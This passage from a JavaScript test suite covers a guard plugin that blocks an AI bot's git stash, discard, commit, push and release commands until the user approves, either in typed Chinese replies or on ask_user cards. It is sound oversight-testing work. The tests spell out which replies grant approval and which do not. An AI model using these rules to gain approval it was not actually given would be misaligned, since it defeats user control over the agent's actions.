  mkdirSync(join(repo, "sub"));
  const facts = await gitFacts(join(repo, "sub"));
  assert.deepEqual([facts.top, facts.branch, facts.upstream, facts.url], [repo, "main", "origin/main", remote]);
  assert.equal(outwardInfo({ kind: "release", what: "git push", out: "push", refs: [], dir: join(repo, "sub") }, facts).key, `push|${repo}|origin|main`);
  assert.deepEqual(await gitFacts(join(root, "none")), { top: undefined, branch: undefined, upstream: undefined, url: undefined });
  assert.deepEqual(await gitFacts(undefined), {});
});

// What qiao-bot's questionReply (src/host/parts.js) sends when the user answers an ask_user card; the
// qiao-bot side builds it with questionReply itself (scripts/qiao-bot/user-changes.test.mjs).
const cardReply = (question, options, selected, custom) => JSON.stringify({
  kind: "answer_to_pending_question", tool: "ask_user", callId: "call-1",
  questions: [{ id: "q-1", question, options: options.map((label) => ({ label })), multiSelect: false }],
  answers: [{ id: "q-1", selected, ...(custom ? { custom } : {}) }],
});

function host({ wrote = [], task = {}, gate } = {}) {
  const key = Symbol.for("qiao.bot");
  const before = globalThis[key];
  globalThis[key] = { isBotSession: (id) => id.startsWith("bot-"), taskKey: (id) => task[id], botWrote: (file) => wrote.includes(file), ...(gate ? { outwardGate: gate } : {}) };
  const listeners = {};
  const effects = [];
  return {
    restore: () => { globalThis[key] = before; for (const undo of effects) undo?.(); },
    setGate: (fn) => { if (fn) globalThis[key].outwardGate = fn; else delete globalThis[key].outwardGate; },
    async load() {
      const { apply } = await import(join(ROOT, "internal/app/plugins/dsh-qiao-guard/index.js"));
      apply({ inject: () => {}, effect: (fn) => { effects.push(fn()); }, on: (name, fn) => { listeners[name] = fn; }, logger: { warn: () => {} } });
    },
    listeners: () => listeners,
    run: (session, command) => listeners["tools/pre-execute"]({ name: "bash", arguments: { command }, agent: { id: session.id, session } }, async () => ({ kind: "run" })),
    says: (id, text, kind = "user") => listeners["session/event"]({ id }, { type: "user/message", data: { source: { kind }, content: [{ type: "text", text }] } }),
    // The Bot asks the user in words, or with a card the user answers.
    asks: (id, text = "要我继续吗？") => listeners["session/event"]({ id }, { type: "assistant/message", data: { message: { content: [{ type: "text", text }] } } }),
    card: (id, question, options, selected, custom) => listeners["session/event"]({ id }, { type: "user/message", data: { source: { kind: "user-question-reply" }, content: [{ type: "text", text: cardReply(question, options, selected, custom) }] } }),
  };
}
const chat = (id) => ({ id, header: { cwd: "/tmp/proj" } });

test("review 2026-11-26: after a stop only the user's yes counts, and only for what was stopped (a stash; the outward ones are qiao-bot's card now)", async () => {
  const h = host();
  try {
    await h.load();
    const a = chat("bot-a");
    const stash = "git stash push -- src/a.js";
    assert.equal((await h.run(a, stash)).kind, "deny");
    // Any other word is not a yes; a no is a no. Each leaves it stopped.
    h.asks("bot-a", "要把 src/a.js 收起来吗？");
    h.says("bot-a", "那三个文件是谁改的？");
    assert.equal((await h.run(a, stash)).kind, "deny");
    h.asks("bot-a", "要把 src/a.js 收起来吗？");
    h.says("bot-a", "先别动");
    assert.equal((await h.run(a, stash)).kind, "deny");
    // Another Bot's message is not the user's.
    h.asks("bot-a", "要把 src/a.js 收起来吗？");
    h.says("bot-a", "好", "bot");
    assert.equal((await h.run(a, stash)).kind, "deny");
    // Review 2 (2026-11-26): a yes the Bot did not ask for is no answer.
    h.asks("bot-a", "已经准备好了，等你点头。");
    h.says("bot-a", "好的");
    assert.equal((await h.run(a, stash)).kind, "deny");
    h.asks("bot-a", "要把 src/a.js 收起来吗？");
    h.says("bot-a", "好，收起来吧");
    assert.equal((await h.run(a, stash)).kind, "run");
    // The yes was for those files: another file, the whole tree still wait for their own.
    assert.equal((await h.run(a, "git stash push -- src/b.js")).kind, "deny");
    assert.equal((await h.run(a, "git stash")).kind, "deny");
    // A yes in one conversation opens nothing in another.
    assert.equal((await h.run(chat("bot-b"), stash)).kind, "deny");
    // A yes before anything was stopped opens nothing.
    h.asks("bot-c");
    h.says("bot-c", "好");
    assert.equal((await h.run(chat("bot-c"), stash)).kind, "deny");
  } finally { h.restore(); }
});

test("review 2026-11-26 (kept in the book): several things wait at once; a plain yes is for what the question names, or the only one waiting", async () => {
  const { consentBook } = await import(join(ROOT, "internal/app/plugins/dsh-qiao-guard/lib/asks.js"));
  const book = consentBook({ now: () => 0 });
  const kinds = (list) => (list ?? []).map((item) => item.group).sort();
  const wait = () => {
    book.stopped("s", { kind: "changes", key: ["a"], group: "stash", task: "T" });
    book.stopped("s", { kind: "write", key: "b", group: "write", task: "T" });
  };
  wait();
  book.botSaid("s", "要我继续吗？");
  assert.deepEqual(kinds(book.typed("s", "可以")), [], "names neither: neither");
  wait();
  book.botSaid("s", "要把改动收起来吗？");
  assert.deepEqual(kinds(book.typed("s", "可以")), ["stash"]);
  wait();
  book.botSaid("s", "收起来以后再改 b，要收起来并修改吗？");
  assert.deepEqual(kinds(book.typed("s", "可以")), ["stash", "write"]);
  wait();
  book.botSaid("s", "怎么处理？");
  assert.deepEqual(kinds(book.typed("s", "改吧")), ["write"], "a named yes is for what it names");
});

test("a Bot's subagent is read as the conversation that started it: its yes and the Bot's own files", async () => {
  const h = host({ wrote: ["/tmp/proj/src/new.js"] });
  try {
    await h.load();
    assert.equal((await h.run(chat("bot-dev"), "git checkout -- src/new.js")).kind, "run", "its own file");
    assert.equal((await h.run(chat("bot-dev"), "git checkout -- src/old.js")).kind, "deny");
    const sub = (parent) => ({ id: "sub-1", header: { cwd: "/tmp/proj", origin: "subagent", parentSession: parent } });
    assert.equal((await h.run(sub("bot-dev"), "git checkout -- src/new.js")).kind, "run");
    assert.equal((await h.run(sub("bot-seat"), "git stash push -- src/a.js")).kind, "deny");
    h.asks("bot-seat", "要把 src/a.js 收起来吗？");
    h.says("bot-seat", "同意");
    assert.equal((await h.run(sub("bot-seat"), "git stash push -- src/a.js")).kind, "run", "the user's yes in the parent conversation");
  } finally { h.restore(); }
});

test("review 2 (2026-11-26): the answer on an ask_user card is what the user picked, not the card's other options", async () => {
  const { cardAnswer, cardSaysYes } = await import(join(ROOT, "internal/app/plugins/dsh-qiao-guard/lib/asks.js"));
  const text = cardReply("要现在发版 0.1.72 吗？", ["发版", "先不发", "不要"], ["发版"]);
  assert.ok(text.length > 200, "longer than a typed yes may be");
  assert.deepEqual(cardAnswer(text), [{ text: "发版", picked: true }]);
  assert.equal(cardSaysYes(cardAnswer(text), "release"), true);
  assert.equal(cardSaysYes(cardAnswer(text), "push"), true, "a release takes its push along");
  assert.equal(cardSaysYes(cardAnswer(text), "commit"), false, "another thing");
  for (const [selected, group] of [[["好"], "commit"], [["Yes"], "push"], [["提交"], "commit"], [["收起来"], "stash"], [["同意，推送"], "push"], [["可以，改吧"], "write"]]) {
    assert.equal(cardSaysYes(cardAnswer(cardReply("继续吗？", [...selected, "不要", "先别动"], selected)), group), true, selected[0]);
  }
  for (const selected of [["先不发"], ["不要"], ["保留我的改动"], ["晚点再发"], ["再看看"]]) {
    assert.equal(cardSaysYes(cardAnswer(cardReply("要现在发版吗？", ["发版", ...selected], selected)), "release"), false, selected[0]);
  }
  assert.equal(cardSaysYes(cardAnswer(cardReply("发吗？", ["发版", "先不发"], [], "发吧")), "release"), true, "their own words");
  assert.equal(cardSaysYes(cardAnswer(cardReply("发吗？", ["发版", "先不发"], [], "等我看完再说")), "release"), false);
  for (const other of [JSON.stringify({ kind: "answer_to_pending_handoff", outcome: "done" }), "好", "{"]) assert.equal(cardAnswer(other), undefined, other);
});

test("review 2 (2026-11-26): stopped, asked with a card, said yes on it: only that thing runs; said no on it: still stopped", async () => {
  const h = host();
  try {
    await h.load();
    const a = chat("bot-a");
    assert.equal((await h.run(a, "git stash push -- src/a.js")).kind, "deny");
    h.card("bot-a", "src/a.js 有没提交的改动，要收起来吗？", ["收起来", "先别动"], ["收起来"]);
    assert.equal((await h.run(a, "git stash push -- src/a.js")).kind, "run");
    assert.equal((await h.run(a, "git restore src/a.js")).kind, "deny", "a discard never");
    const b = chat("bot-b");
    assert.equal((await h.run(b, "git stash push -- src/a.js")).kind, "deny");
    h.card("bot-b", "要收起来吗？", ["收起来", "先别动"], ["先别动"]);
    assert.equal((await h.run(b, "git stash push -- src/a.js")).kind, "deny");
    // A card answered before anything was stopped opens nothing.
    h.card("bot-c", "要收起来吗？", ["收起来"], ["收起来"]);
    assert.equal((await h.run(chat("bot-c"), "git stash")).kind, "deny");
  } finally { h.restore(); }
});

test("review 2 (2026-11-26): with qiao-bot there, what is stopped and said yes to is kept in its book (host.consent)", async () => {
  const { consentBook } = await import(join(ROOT, "internal/app/plugins/dsh-qiao-guard/lib/asks.js"));
  const h = host({ task: { "bot-seat": "T1#0" } });
  const consent = consentBook();
  globalThis[Symbol.for("qiao.bot")].consent = consent;
  try {
    await h.load();
    const seat = chat("bot-seat");
    assert.equal((await h.run(seat, "git stash push -- src/a.js")).kind, "deny");
    assert.equal(consent.waiting("bot-seat"), true);
    // A group seat's card is answered in the group; qiao-bot tells its book what the user picked.
    h.says("bot-seat", "@Writer 收起来", "bot");
    assert.equal((await h.run(seat, "git stash push -- src/a.js")).kind, "deny", "the group's message is a Bot's to the seat");
    consent.card("bot-seat", [{ text: "收起来", picked: true }]);
    assert.equal((await h.run(seat, "git stash push -- src/a.js")).kind, "run");
    assert.equal((await h.run(seat, "git stash push -- src/b.js")).kind, "deny");
    consent.card("bot-seat", [{ text: "不要", picked: true }]);
    assert.equal((await h.run(seat, "git stash push -- src/b.js")).kind, "deny", "a no on the card");
  } finally { h.restore(); }
});

test("followup (2026-11-26, 中-A): something stopped unasked, then a stash asked about: a plain yes is for the stash only", async () => {
  const { consentBook } = await import(join(ROOT, "internal/app/plugins/dsh-qiao-guard/lib/asks.js"));
  const book = consentBook({ now: () => 0 });
  book.stopped("s", { kind: "write", key: "/p/b.js", group: "write", task: "T" });
  book.botSaid("s", "写入被拦下了，我先处理别的。");
  book.stopped("s", { kind: "changes", key: ["/p/a.js"], group: "stash", task: "T" });
  book.botSaid("s", "src/a.js 有你没提交的改动，要把文件收起来吗？");
  assert.deepEqual(book.typed("s", "好").map((item) => item.group), ["stash"]);
  assert.equal(book.granted("s", { kind: "write", task: "T" }), false, "not what was asked");
  // On a card: the card's question names what a plain yes is for.
  book.stopped("s", { kind: "write", key: "/p/b.js", group: "write", task: "T" });
  book.stopped("s", { kind: "changes", key: ["/p/c.js"], group: "stash", task: "T" });
  assert.deepEqual(book.card("s", [{ text: "好", picked: true }], "要修改 b.js 吗？").map((item) => item.group), ["write"]);
  // In the guard: a stash asked about, a plain yes.
  const h = host();
  try {
    await h.load();
    const a = chat("bot-a");
    assert.equal((await h.run(a, "git stash push -- src/a.js")).kind, "deny");
    h.asks("bot-a", "src/a.js 有你没提交的改动，要把文件收起来吗？");
    h.says("bot-a", "好");
    assert.equal((await h.run(a, "git stash push -- src/a.js")).kind, "run");
  } finally { h.restore(); }
});

test("followup (2026-11-26, 中-B): a Bot's words wait for an answer only when their last sentence asks; links and code are left out", async () => {
  const { endsOnQuestion } = await import(join(ROOT, "internal/app/plugins/dsh-qiao-guard/lib/asks.js"));
  for (const text of ["要推送吗？", "要推送吗?）", "要推送吗？\n", "文件在 https://x.dev/a?b=1 里。要推送吗？"]) assert.equal(endsOnQuestion(text), true, text);
  for (const text of ["要推送吗？我先等你。", "详情见 https://x.dev/a?b=1", "运行 `curl x?y`", "```\nwhat?\n```", "", "已推送。"]) assert.equal(endsOnQuestion(text), false, text);
  const h = host();
  try {
    await h.load();
    const a = chat("bot-a");
    assert.equal((await h.run(a, "git stash")).kind, "deny");
    h.asks("bot-a", "我查了 https://ci.example.com/run?id=3 ，可以收起来。");
    h.says("bot-a", "好");
    assert.equal((await h.run(a, "git stash")).kind, "deny", "a ? in a link is no question");
  } finally { h.restore(); }
});

test("review 2 (2026-11-26): typed yeses: the word of the thing asked about counts; a no, a wait, or a sentence that is not sure does not", () => {
  for (const [text, group] of [["发版", "release"], ["推送吧", "push"], ["提交", "commit"], ["收起来", "stash"], ["可以的", "commit"], ["可以呀", "push"], ["嗯嗯", "release"], ["要", "write"], ["好，提交吧", "commit"], ["改吧", "write"]]) assert.equal(saysYes(text, group), true, text);
  assert.equal(saysYes("提交", "release"), false, "said yes to another thing");
  assert.equal(saysYes("推送吧", "release"), false, "a push is not the release");
  assert.equal(saysYes("发版", "push"), true, "a release takes its push along");
  for (const text of ["好的，不过等我看完", "推迟发版", "可以，但先别推", "改天再说", "好像不对", "发错了吧？"]) assert.equal(saysYes(text, "release"), false, text);
});

test("review 2 (2026-11-26): a no takes back only what it names; the fast path of the outward check reads the same (asked / declined / not sure)", async () => {
  const { asksOf, saidAbout } = await import(join(ROOT, "internal/app/plugins/dsh-qiao-guard/lib/asks.js"));
  const make = (text) => /写|改|做|修|提交|发版|发布/.test(text);
  assert.equal(askedToChange(["修一下登录页，不要改别的"], make), true);
  assert.deepEqual([asksOf(["修好它，不用提交"], make).change, asksOf(["修好它，不用提交"], make).commit], [true, false]);
  assert.deepEqual([askedToRelease(["发 0.1.72 吧，先不要打 tag"], "release"), askedToRelease(["发 0.1.72 吧，先不要打 tag"], "tag")], [true, false]);
  assert.deepEqual([askedToRelease(["推送到远端，不要发版"], "push"), askedToRelease(["推送到远端，不要发版"], "release")], [true, false]);
  assert.deepEqual([askedToRelease(["发版吧", "算了，先别发版"], "push"), askedToRelease(["推送到远端", "先别发版"], "push")], [false, true], "a release's push goes with it; a push asked for itself stays");
  // What decide used to stop on these words, the fast path now answers (qiao-bot's qiao/outward.js).
  assert.equal(saidAbout(["修好它，不用提交"], "commit", make), "declined");
  assert.equal(saidAbout(["把这个 bug 修了"], "commit", make), "asked", "a change takes its commit along");
  assert.equal(saidAbout(["插件页一直在加载，怎么回事"], "commit", make), undefined);
  assert.equal(saidAbout(["推送到远端，不要发版"], "push"), "asked");
  assert.equal(saidAbout(["推送到远端，不要发版"], "release"), "declined");
  assert.equal(saidAbout(["发 0.1.72 吧，先不要打 tag"], "tag"), "declined");
  assert.equal(saidAbout(["发 0.1.72 吧，先不要打 tag"], "release"), "asked");
  assert.equal(saidAbout(["先别推"], "push"), "declined");
  assert.equal(saidAbout(["不要发版"], "push"), "declined", "a release's no takes its push along");
  assert.equal(saidAbout(["先别推", "好了，推送吧"], "push"), "asked", "the later word counts");
  assert.equal(saidAbout(["先别推", "好了，都推"], "push"), undefined, "a later word the rules cannot read is the model's, the earlier no does not stand over it");
  assert.equal(saidAbout(["推吧", "算了先别推"], "push"), "declined");
  // Not sure: the model decides (2026-11-27's words, a mention, a question).
  for (const text of ["@小满 都推", "都推", "推送kb仓库", "推送通知收不到", "能发了吗", "我自己发"]) assert.equal(saidAbout([text], text.includes("发") ? "release" : "push"), undefined, text);
  assert.equal(saidAbout([], "push"), undefined);
  assert.equal(saidAbout(["x"], "other"), undefined);
});

test("review 2 (2026-11-26): `cd` and `git -C` are followed to find the file a checkout names; a Bot's own files are found the same way", () => {
  const user = `${CWD}/sub/a.js`;
  const exists = (file) => file === user;
  assert.equal(decide(bash("cd sub && git checkout a.js"), { ...BOT, exists })?.info.code, "qiao-guard/discard-changes");
  assert.equal(decide(bash("git -C sub checkout a.js"), { ...BOT, exists })?.info.code, "qiao-guard/discard-changes");
  assert.equal(decide(bash(`git -C ${CWD}/sub checkout a.js`), { ...BOT, exists })?.info.code, "qiao-guard/discard-changes");
  assert.equal(decide(bash("cd sub && git -C .. checkout sub/a.js"), { ...BOT, exists })?.info.code, "qiao-guard/discard-changes");
  assert.equal(decide(bash("cd sub && git checkout main"), { ...BOT, exists }), undefined, "a branch");
  assert.deepEqual(decide(bash("cd sub && git checkout -- a.js"), BOT).pending.key, [user]);
  const mine = { ...BOT, botWrote: (file) => file === user };
  assert.equal(decide(bash("cd sub && git checkout -- a.js"), mine), undefined, "its own file, found after the cd");
  assert.equal(decide(bash("git -C sub restore a.js"), mine), undefined);
  assert.equal(decide(bash("cd \"$X\" && git checkout -- a.js"), mine).kind, "deny", "a place it cannot tell: not taken for the Bot's");
});

test("review 2 (2026-11-26): `git stash push <files>` without `--` names its files", () => {
  assert.deepEqual(judgeDiscard("git stash push src/a.js", { cwd: CWD }).paths, [`${CWD}/src/a.js`]);
  assert.deepEqual(judgeDiscard("git stash push -m wip src/a.js").paths, ["src/a.js"]);
  assert.deepEqual(judgeDiscard("git stash save wip").paths, []);
  const yes = [{ kind: "changes", key: [`${CWD}/src/a.js`] }];
  assert.equal(decide(bash("git stash push src/a.js"), { ...BOT, grants: yes }), undefined);
  assert.equal(decide(bash("git stash push src/a.js src/b.js"), { ...BOT, grants: yes }).kind, "deny");
});

test("review 2 (2026-11-26): a yes holds in its task only", async () => {
  const task = { "bot-a": "chat#1" };
  const h = host({ task });
  try {
    await h.load();
    const a = chat("bot-a");
    assert.equal((await h.run(a, "git stash")).kind, "deny");
    h.card("bot-a", "要收起来吗？", ["收起来", "不要"], ["收起来"]);
    assert.equal((await h.run(a, "git stash")).kind, "run");
    task["bot-a"] = "chat#2";
    assert.equal((await h.run(a, "git stash")).kind, "deny", "the user's next request asks again");
  } finally { h.restore(); }
});

test("low (2026-11-26): a question in bold, with an emoji after it, or with a note in brackets after it still asks; a sentence that does not end on a question does not", async () => {
  const { endsOnQuestion } = await import(join(ROOT, "internal/app/plugins/dsh-qiao-guard/lib/asks.js"));
  for (const text of [
    "**要推送吗？**", "__要推送吗?__", "*要推送吗？*", "要推送吗？🙂", "要推送吗？ 👍🏻", "要推送吗？🇨🇳", "要推送吗？❤️",
    "要推送吗？（推送后别人能看到）", "要推送吗？(push 以后别人能看到)", "**要推送吗？**（推送后别人能看到）🙂",
    "要推送吗？（推送后别人能看到）（大约一分钟）", "已推送（要看日志吗？）",
  ]) assert.equal(endsOnQuestion(text), true, text);
  for (const text of [
    "已推送。🙂", "**已推送。**", "已推送 🎉", "已推送。（推送后别人能看到）", "已推送（要的话说一声）",
    "要推送吗？我先等你。🙂", "要推送吗？（推送后别人能看到）然后我就发版。", "（要推送吗？）我先推了。",
    "**注意？** 已推送。", "已推送（详见 https://x.dev/a?b=1）", "要推送吗？\n（\n推送后别人能看到\n）",
    `要推送吗？（${"很".repeat(130)}）`, "（推送后别人能看到）",
  ]) assert.equal(endsOnQuestion(text), false, text);
  const h = host();
  try {
    await h.load();
    const a = chat("bot-a");
    assert.equal((await h.run(a, "git stash")).kind, "deny");
    h.asks("bot-a", "改好了。**要收起来吗？**（收起来以后还能拿回来）🙂");
    h.says("bot-a", "好");
    assert.equal((await h.run(a, "git stash")).kind, "run", "the yes to a bold question with a note and an emoji counts");
    const b = chat("bot-b");
    assert.equal((await h.run(b, "git stash")).kind, "deny");
    h.asks("bot-b", "收起被拦下了。🙂（我先不收）");
    h.says("bot-b", "好");
    assert.equal((await h.run(b, "git stash")).kind, "deny", "no question, no answer");
  } finally { h.restore(); }
});

test("low (2026-11-26): an answer more than 30 minutes after the question says yes to nothing, typed or on a card; the next stop tells the Bot to ask again", async () => {
  const { consentBook, ANSWER_IDLE_MS, LATE_NOTE } = await import(join(ROOT, "internal/app/plugins/dsh-qiao-guard/lib/asks.js"));
  assert.equal(ANSWER_IDLE_MS, 30 * 60 * 1000);
  let clock = 1_000_000;
  const book = consentBook({ now: () => clock });
  const push = { kind: "release", key: "git push", group: "push", task: "T" };
  // A card answered within the half hour: a yes.
  book.stopped("s", push);
  clock += 29 * 60 * 1000;
  assert.equal(book.card("s", [{ text: "推送", picked: true }], "要推送吗？").length, 1);
  assert.equal(book.granted("s", { kind: "release", task: "T" }), true);
  assert.equal(book.late("s"), false);
  // Later than that: no yes, nothing waits any more, and it is marked late until the next stop.
  const b = consentBook({ now: () => clock });
  b.stopped("s", push);
  b.botSaid("s", "要推送吗？");
  clock += 31 * 60 * 1000;
  assert.deepEqual(b.card("s", [{ text: "推送", picked: true }], "要推送吗？"), []);
  assert.equal(b.granted("s", { kind: "release", task: "T" }), false);
  assert.equal(b.waiting("s"), false);
  assert.equal(b.late("s"), true);
  b.stopped("s", push);
  assert.equal(b.late("s"), false, "told once, at the next stop");
  // The Bot speaking again after the stop moves the clock: what counts is the last time it asked.
  clock += 40 * 60 * 1000;
  b.botSaid("s", "还要推送吗？");
  clock += 10 * 60 * 1000;
  assert.equal(b.card("s", [{ text: "推送", picked: true }], "要推送吗？").length, 1);
  // The caller that knows when the card went out says so, either way.
  b.stopped("s", { ...push, key: "git push origin" });
  assert.deepEqual(b.card("s", [{ text: "推送", picked: true }], "要推送吗？", { late: true }), []);
  b.stopped("s", { ...push, key: "git push origin" });
  clock += 2 * 60 * 60 * 1000;
  assert.equal(b.card("s", [{ text: "推送", picked: true }], "要推送吗？", { late: false }).length, 1);
  // Typed: the same limit.
  const c = consentBook({ now: () => clock });
  c.stopped("s", push);
  c.botSaid("s", "要推送吗？");
  clock += 31 * 60 * 1000;
  assert.deepEqual(c.typed("s", "好"), []);
  assert.equal(c.granted("s", { kind: "release", task: "T" }), false);
  // In the guard: the stop after a late answer says to ask again; the one after that does not.
  const h = host({ task: { "bot-a": "T" } });
  const consent = consentBook({ now: () => clock });
  globalThis[Symbol.for("qiao.bot")].consent = consent;
  try {
    await h.load();
    const a = chat("bot-a");
    const first = await h.run(a, "git stash");
    assert.equal(first.kind, "deny");
    assert.equal(first.reason.includes(LATE_NOTE), false);
    consent.botSaid("bot-a", "要收起来吗？");
    clock += 31 * 60 * 1000;
    consent.card("bot-a", [{ text: "收起来", picked: true }], "要收起来吗？");
    const again = await h.run(a, "git stash");
    assert.equal(again.kind, "deny", "a late card is no yes");
    assert.ok(again.reason.endsWith(LATE_NOTE), again.reason);
    const third = await h.run(a, "git stash");
    assert.equal(third.reason.includes(LATE_NOTE), false);
    consent.card("bot-a", [{ text: "收起来", picked: true }], "要收起来吗？");
    assert.equal((await h.run(a, "git stash")).kind, "run", "asked again and answered in time");
  } finally { h.restore(); }
});

test("low review (2026-11-26, 4): a `?` stuck to an identifier, and a lone `_` or `*` after it, is no question; a question's last sentence is what a plain yes is for", async () => {
  const { endsOnQuestion, lastQuestion } = await import(join(ROOT, "internal/app/plugins/dsh-qiao-guard/lib/asks.js"));
  for (const text of ["正则写成 a?（可选）", "用法：foo?_", "__init__?__", "改成 foo_bar?", "要推送吗？_", "要推送吗？*", "x?"]) assert.equal(endsOnQuestion(text), false, text);
  for (const text of ["Should we push?", "Ready to ship v2?", "**Push now?**", "要推送吗?", "__要推送吗？__"]) assert.equal(endsOnQuestion(text), true, text);
  assert.equal(lastQuestion("推送被拦了。**要推送吗？**（推送后别人能看到）"), "要推送吗？");
  assert.equal(lastQuestion("看过了。要看日志吗？（发版前会再问你）"), "要看日志吗？");
  assert.equal(lastQuestion("提交和推送都准备好了，要提交并推送吗？"), "提交和推送都准备好了，要提交并推送吗？");
  assert.equal(lastQuestion("已推送。"), "");
  // A plain yes is for what the asking sentence names, not what a note after it names.
  const { consentBook } = await import(join(ROOT, "internal/app/plugins/dsh-qiao-guard/lib/asks.js"));
  const book = consentBook({ now: () => 0 });
  book.stopped("s", { kind: "changes", key: [], group: "stash", task: "T" });
  book.stopped("s", { kind: "write", key: "/p/a.js", group: "write", task: "T" });
  book.botSaid("s", "都准备好了。要收起来吗？（修改前会再问你）");
  assert.deepEqual(book.typed("s", "好").map((item) => item.group), ["stash"], "the write named only in the note");
});

test("low review (2026-11-26, 3): the ask-again note after a late answer holds for half an hour and for that task only", async () => {
  const { consentBook } = await import(join(ROOT, "internal/app/plugins/dsh-qiao-guard/lib/asks.js"));
  let clock = 1_000_000;
  const book = consentBook({ now: () => clock });
  const push = { kind: "release", key: "git push", group: "push", task: "T#0" };
  const lateAnswer = () => {
    book.stopped("s", push);
    clock += 31 * 60 * 1000;
    book.card("s", [{ text: "推送", picked: true }], "要推送吗？");
  };
  lateAnswer();
  assert.equal(book.late("s", "T#0"), true);
  assert.equal(book.late("s", "U#0"), false, "another task");
  assert.equal(book.late("s"), true, "task not known");
  clock += 31 * 60 * 1000;
  assert.equal(book.late("s", "T#0"), false, "half an hour later");
  assert.equal(book.late("s"), false);
  lateAnswer();
  assert.equal(book.late("s", "T#0"), true);
  book.card("s", [{ text: "推送", picked: true }], "要推送吗？");
  assert.equal(book.late("s", "T#0"), true, "a card with nothing waiting leaves it");
  book.stopped("s", push);
  assert.equal(book.late("s", "T#0"), false, "told at the next stop");
});

test("low review (2026-11-26, 4): a keycap emoji or emphasis around the note still asks; long runs of joiners, brackets or letters take linear time", async () => {
  const { endsOnQuestion } = await import(join(ROOT, "internal/app/plugins/dsh-qiao-guard/lib/asks.js"));
  for (const text of ["要推送吗？ 1️⃣", "要推送吗？*（说明）*", "要推送吗？**（说明）**"]) assert.equal(endsOnQuestion(text), true, text);
  for (const text of ["已推送。*（说明）*", "要推送吗？*（说明）"]) assert.equal(endsOnQuestion(text), false, text);
  const n = 200_000;
  const started = performance.now();
  for (const text of ["?" + "‍".repeat(n) + "x", "?" + " ".repeat(n) + "x", "(".repeat(n) + "x", "a".repeat(n) + "?", "_".repeat(n), "*".repeat(n) + "?", ("（" + "a".repeat(119)).repeat(n / 120) + "x", "）".repeat(n)]) endsOnQuestion(text);
  assert.ok(performance.now() - started < 2000, `took ${performance.now() - started} ms`);
});

test("low review 3 (2026-11-26, 3): a plain yes: the asking sentence first, then the whole message; brackets and a run of question marks are one sentence; nothing named and several waiting: none", async () => {
  const { consentBook, lastQuestion } = await import(join(ROOT, "internal/app/plugins/dsh-qiao-guard/lib/asks.js"));
  assert.equal(lastQuestion("要发版（v1.2）吗？"), "要发版（v1.2）吗？");
  assert.equal(lastQuestion("要发版吗？？"), "要发版吗？？");
  assert.equal(lastQuestion("已推送（要看日志吗？）"), "已推送（要看日志吗？");
  const yes = (said, answer = "好") => {
    const book = consentBook({ now: () => 0 });
    book.stopped("s", { kind: "release", key: "v1.2", group: "release", task: "T" });
    book.stopped("s", { kind: "commit", key: "c", group: "commit", task: "T" });
    book.botSaid("s", said);
    return book.typed("s", answer).map((item) => item.kind).sort();
  };
  assert.deepEqual(yes("要发版（v1.2）吗？"), ["release"]);
  assert.deepEqual(yes("要发版吗？？"), ["release"]);
  assert.deepEqual(yes("要发版吗？可以的话我就开始，好吗？"), ["release"], "the last sentence names nothing: the whole message");
  assert.deepEqual(yes("已推送（要看日志吗？）"), [], "names neither the release nor the commit");
  assert.deepEqual(yes("要我继续吗？"), [], "nothing named, two waiting: neither");
  assert.deepEqual(yes("提交和发版都准备好了，要提交并发版吗？"), ["commit", "release"]);
  assert.deepEqual(yes("要提交吗？（发版前会再问你）"), ["commit"]);
  // One thing waiting and nothing named: that one, as before.
  const one = consentBook({ now: () => 0 });
  one.stopped("s", { kind: "commit", key: "c", group: "commit", task: "T" });
  one.botSaid("s", "要我继续吗？");
  assert.deepEqual(one.typed("s", "好").map((item) => item.kind), ["commit"]);
});

test("low review 3 (2026-11-26, 4): a card asked before a thing was stopped does not say yes to it", async () => {
  const { consentBook } = await import(join(ROOT, "internal/app/plugins/dsh-qiao-guard/lib/asks.js"));
  let clock = 1000;
  const book = consentBook({ now: () => clock });
  const asked = clock;
  clock += 60_000;
  book.stopped("s", { kind: "release", key: "origin", group: "push", task: "T" });
  assert.deepEqual(book.card("s", [{ text: "好", picked: true }], "要不要顺便看下日志？", { late: false, askedAt: asked }), []);
  book.stopped("s", { kind: "release", key: "origin", group: "push", task: "T" });
  assert.deepEqual(book.card("s", [{ text: "推送", picked: true }], "要推送吗？", { late: false, askedAt: asked }), [], "even when it names it");
  // Asked after the stop: a yes. Stopped again before the answer: still the first stop counts.
  book.stopped("s", { kind: "release", key: "origin", group: "push", task: "T" });
  const after = clock;
  clock += 1000;
  book.stopped("s", { kind: "release", key: "origin", group: "push", task: "T" });
  assert.equal(book.card("s", [{ text: "推送", picked: true }], "要推送吗？", { late: false, askedAt: after }).length, 1);
});

// 规格 §11（12-09，实验室 a:pack-publish-retry）：工作区不在 git 仓库里、用 publish.sh 发笔记，是发内容，不是 dev 发版。
async function publishBench() {
  const { execFileSync } = await import("node:child_process");
  const { mkdtempSync, mkdirSync, realpathSync, writeFileSync } = await import("node:fs");
  const { tmpdir } = await import("node:os");
  const root = realpathSync(mkdtempSync(join(tmpdir(), "guard-publish-")));
  const ws = join(root, "pack-publish-retry");
  mkdirSync(join(ws, "tools"), { recursive: true });
  mkdirSync(join(ws, "待发"));
  writeFileSync(join(ws, "tools", "publish.sh"), "#!/usr/bin/env bash\n");
  const repo = join(root, "qiao");
  mkdirSync(join(repo, "scripts"), { recursive: true });
  writeFileSync(join(repo, "scripts", "release.sh"), "#!/usr/bin/env bash\n");
  writeFileSync(join(repo, "scripts", "publish.sh"), "#!/usr/bin/env bash\n");
  execFileSync("git", ["-C", repo, "init", "-q", "-b", "main"]);
  execFileSync("git", ["-C", repo, "-c", "user.name=t", "-c", "user.email=t@t", "commit", "-q", "--allow-empty", "-m", "x"]);
  return { root, ws, repo };
}

test("§11: a publish script whose folders are all outside git is content publishing: kind publish, its object the script and the piece; the lab's shapes share one key", async () => {
  const { outwardOf, outwardInfo, inGitRepo } = await import(join(ROOT, "internal/app/plugins/dsh-qiao-guard/index.js"));
  const { ws, repo } = await publishBench();
  const infos = (command, cwd = ws) => outwardOf(bash(command), { cwd, home: HOME, windows: false }).map((hit) => outwardInfo(hit, {}));
  assert.equal(inGitRepo(ws), false);
  assert.equal(inGitRepo(join(repo, "scripts")), true);
  assert.equal(inGitRepo("/no/such/folder"), undefined, "a folder that is not there is not told");
  const key = `publish|${ws}/tools/publish.sh|${ws}/待发/02-三分钟早餐.md`;
  // The commands of the lab run (marks.jsonl): `$?`, `;`, sleep, a cd to the same folder, 2>&1.
  for (const [command, cwd] of [
    ['bash tools/publish.sh 待发/02-三分钟早餐.md; echo "[exit: $?]"', ws],
